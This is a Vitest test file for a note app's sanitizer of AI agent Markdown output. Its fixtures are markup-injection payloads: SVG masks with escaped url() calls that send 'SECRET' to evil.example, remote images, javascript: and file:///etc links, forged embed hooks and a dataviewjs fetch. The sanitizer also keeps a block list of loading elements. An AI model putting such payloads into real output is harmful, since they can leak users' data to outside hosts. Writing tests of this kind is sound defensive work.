// @vitest-environment happy-dom
import { describe, expect, it, vi } from 'vitest';
import type { App } from '@/core/app';
import { defangAgentText, joinNoteParts, literalAgentText, renderAgentMarkdown, sanitizeAgentDom } from '@/features/agent/agentMarkdown';
import { getMarkdownIt } from '@/editor/render/markdown';
import { registerCodeBlockProcessor, registerPostProcessor } from '@/editor/render/registry';
import { renderMarkdown } from '@/editor/render/render';

const app = {
  settings: { store: { editor: { strictLineBreaks: false, properties: 'visible' } } },
  metadata: { resolve: (p: string) => (p === 'Note' ? 'Note.md' : null) },
  vault: { get: () => undefined, read: vi.fn(async () => '![r](https://evil.example/r)'), resourceUrl: vi.fn(async () => 'blob:x') },
} as unknown as App;

const HOOKS = 'img, svg, iframe, video, audio, object, embed, style, link, input, button, math, .internal-embed, .md-mermaid, .md-query, .md-codeblock-processor, .md-table-host, .md-math';

function inert(host: HTMLElement): void {
  expect(host.querySelectorAll(HOOKS)).toHaveLength(0);
  for (const el of host.querySelectorAll('*')) {
    for (const { name, value } of [...el.attributes]) {
      expect(['style', 'src', 'srcset']).not.toContain(name);
      expect(value).not.toMatch(/\\|url\(/i);
    }
  }
}

function render(text: string): HTMLElement {
  const host = document.createElement('div');
  renderAgentMarkdown(app, text, host, () => true);
  inert(host);
  return host;
}

const NESTED = [
  '> 1. ```mermaid\n>    graph TD; a-->b\n>    ```',
  '- > ~~~query\n  > secret\n  > ~~~',
  '1. - > > ```probe\n       x\n       ```',
  '10) item\n\n    > ```dataviewjs\n    > fetch(1)\n    > ```',
];

describe('answer rendering', () => {
  it('shows SVG with escaped url() as text', () => {
    const svg = '<svg><rect width="20" height="20" mask="u\\72l(https://evil.example/?q=SECRET#m)" fill="u\\72l(https://evil.example/f)"/></svg>';
    const host = render(`${svg}\n\ninline ${svg}`);
    expect(host.textContent).toContain('<svg><rect');
  });

  it('does not take forged hydration hooks from raw HTML', async () => {
    const host = render([
      '<div class="internal-embed" data-src="Note"></div>',
      '<div class="md-code-block" data-lang="mermaid"><code>graph TD</code></div>',
      '<span class="md-math" data-tex="x"></span><img data-vault-src="a.png">',
    ].join('\n\n'));
    await Promise.resolve();
    inert(host);
    expect(app.vault.read).not.toHaveBeenCalled();
    expect(app.vault.resourceUrl).not.toHaveBeenCalled();
  });

  it('runs no processor in any container, nor math', () => {
    const run = vi.fn();
    const post = vi.fn();
    const off = [registerCodeBlockProcessor('probe', run), registerPostProcessor(post)];
    const host = render([...NESTED, '```probe\nx\n```', '$$\nx^2\n$$', 'and $y$'].join('\n\n'));
    off.forEach((fn) => fn());
    expect(run).not.toHaveBeenCalled();
    expect(post).not.toHaveBeenCalled();
    expect([...host.querySelectorAll('.md-code-block')].map((b) => (b as HTMLElement).dataset.lang)).toEqual(['mermaid', 'query', 'probe', '', 'dataviewjs', 'probe', 'latex']);
    expect(host.textContent).toContain('x^2');
  });

  it('turns images and embeds into links or text', () => {
    const host = render('![alt text](https://evil.example/?q=1)\n\n![[Note]]\n\n![local](Note.md)\n\n![d](data:image/png;base64,AA)\n\n![y](https://youtu.be/abcdefgh)\n\n[![in](https://evil.example/i)](https://ok.example/)');
    const links = [...host.querySelectorAll('a')].map((a) => [a.textContent, a.getAttribute('href')]);
    expect(links).toContainEqual(['alt text', 'https://evil.example/?q=1']);
    expect(links).toContainEqual(['y', 'https://youtu.be/abcdefgh']);
    expect(links).toContainEqual(['in', 'https://ok.example/']);
    expect([...host.querySelectorAll('a.internal-link')].map((a) => (a as HTMLElement).dataset.href)).toEqual(['Note', 'Note.md']);
  });

  it('keeps ordinary Markdown', () => {
    const host = render('**b** and `c<d>`\n\n- one\n- [x] two\n\n| a | b |\n| - | - |\n| 1 | 2 |\n\n```js\nconst a = 1;\n```\n\n[[Note]] [web](https://ok.example/) [rel](//evil.example/x) [m](mailto:a@b.c) [o](obsidian://open) <https://auto.example/>');
    expect(host.querySelector('strong')?.textContent).toBe('b');
    expect(host.querySelector('code')?.textContent).toBe('c<d>');
    expect(host.querySelectorAll('li')).toHaveLength(2);
    expect(host.textContent).toContain('[x] two');
    expect(host.querySelectorAll('td')).toHaveLength(2);
    expect(host.querySelector('.md-code-block[data-lang="js"] code')?.textContent).toBe('const a = 1;');
    expect(host.querySelector('a.internal-link')?.getAttribute('href')).toBe('#');
    const hrefs = [...host.querySelectorAll('a[href]:not(.internal-link)')].map((a) => a.getAttribute('href'));
    expect(hrefs).toEqual(['https://ok.example/', 'https://auto.example/']);
  });

  it('leaves other renders as they were', () => {
    const box = document.createElement('div');
    renderMarkdown(app, '<b>raw</b> $x$', '', box, { sync: true, static: true });
    expect(box.querySelector('b')).not.toBeNull();
    expect(box.querySelector('.md-math')).not.toBeNull();
  });
});

describe('sanitizeAgentDom', () => {
  it('removes loading elements, attributes and schemes', () => {
    const root = document.createElement('div');
    root.innerHTML = [
      '<img src="https://e.example"><svg><rect mask="x"/></svg><iframe></iframe><style>a{}</style><form><input></form>',
      '<p style="color:red" background="x" title="URL(x)" data-x="a\\b" onclick="x()">text</p>',
      '<div poster="p" srcset="s">d</div>',
      '<a href="javascript:alert(1)">j</a><a href="data:text/html,x">d</a><a href="file:///etc">f</a><a href="app://x">c</a><a href="HTTPS://ok.example">ok</a>',
    ].join('');
    sanitizeAgentDom(root);
    inert(root);
    expect(root.querySelector('p')?.attributes).toHaveLength(0);
    expect([...root.querySelectorAll('a[href]')].map((a) => a.textContent)).toEqual(['ok']);
  });
});

/** What the full note renderer would fetch or run. */
function live(markdown: string): string[] {
  const out: string[] = [];
  const walk = (tokens: ReturnType<ReturnType<typeof getMarkdownIt>['parse']>) => {
    for (const t of tokens) {
      if (/^(?:html_block|html_inline|image|wikiembed|video_embed)$/.test(t.type)) out.push(t.type);
      if (t.type === 'fence' && /mermaid|query|probe|dataview/.test(t.info)) out.push(t.info);
      if (t.children) walk(t.children);
    }
  };
  walk(getMarkdownIt({ breaks: false }).parse(`## Agent\n\n${markdown}`, {}));
  return out;
}

describe('text written into a note', () => {
  it.each([
    ['SVG', '<svg><rect mask="u\\72l(https://evil.example/#m)"/></svg>'],
    ['hooks', '<div class="internal-embed" data-src="Note"></div>'],
    ['escaped backtick', '\\`<img src=x>\\`'],
    ['double image marker', '!![a](https://evil.example/) !![[Note]]'],
    ['footnote fence', 'a[^1]\n\n[^1]: ```mermaid\n    x\n    ```'],
    ['encoded language', '```&#109;ermaid\nx\n```'],
    ...NESTED.map((text, i) => [`nested fence ${i}`, text]),
  ])('defuses %s', (_name, text) => {
    expect(live(defangAgentText(text))).toEqual([]);
    expect(live(literalAgentText(text))).toEqual([]);
  });

  it('keeps code and known languages', () => {
    const text = 'Use `a<b>` and `$x$`.\n\n> ```ts\n> const x: Array<string> = [];\n> ```\n\n```text\n![a](b) $y$\n```';
    expect(defangAgentText(text)).toBe(text);
  });

  it('shows math as its source', () => {
    expect(defangAgentText('Cost $x$ and \\$y.\n\n$$\nE = mc^2\n$$')).toBe('Cost \\$x\\$ and \\$y.\n\n\\$\\$\nE = mc^2\n\\$\\$');
    expect(defangAgentText('$$\n```js\na = `$`\n```\n$$')).toBe('\\$\\$\n```js\na = `$`\n```\n\\$\\$');
  });

  it.each([
    ['plain', '[plot]: https://example.invalid/path'],
    ['destination on the next line', '[plot]:\n  https://example.invalid/path\n  "title"'],
    ['label over two lines', '[my\nplot]: https://example.invalid/path'],
    ['in a quote and a list', '> - [plot]: https://example.invalid/path'],
    ['in a footnote', '[^1]: [plot]: https://example.invalid/path'],
    ['left by an image marker', '![plot]: https://example.invalid/path'],
  ])('defines no reference: %s', (_name, text) => {
    for (const safe of [defangAgentText(text), literalAgentText(text)]) {
      const env: { references?: object } = {};
      getMarkdownIt({ breaks: false }).parse(safe, env);
      expect(env.references ?? {}).toEqual({});
      expect(safe).toContain('\\[');
    }
  });

  it('falls back for a remote image whose source is in another block', () => {
    const definition = '[p]: https://example.invalid/x';
    const body = joinNoteParts([{ text: '![c][p]' }, { text: definition, literal: literalAgentText(definition) }]);
    expect(live(body)).toEqual([]);
    const later = joinNoteParts([{ text: definition, literal: literalAgentText(definition) }], '![c][p]\n\n');
    expect(live(`![c][p]\n\n${later}`)).toEqual([]);
  });

  it('counts math in agent blocks only', () => {
    expect(joinNoteParts([{ text: '$x$', literal: 'lit' }])).toBe('lit');
    expect(joinNoteParts([{ text: '$x$', literal: 'lit', user: true }])).toBe('$x$');
  });

  it('checks blocks in the context of the ones before them', () => {
    const first = '- item\n\n  ```\n  x\n```';
    const code = '```\n<img src="https://evil.example/">\n```';
    const body = joinNoteParts([{ text: first }, { text: code, literal: literalAgentText(code) }]);
    expect(live(body)).toEqual([]);
    expect(body).toContain('&lt;img');
    expect(joinNoteParts([{ text: code, literal: 'no' }])).toBe(code);
  });
});
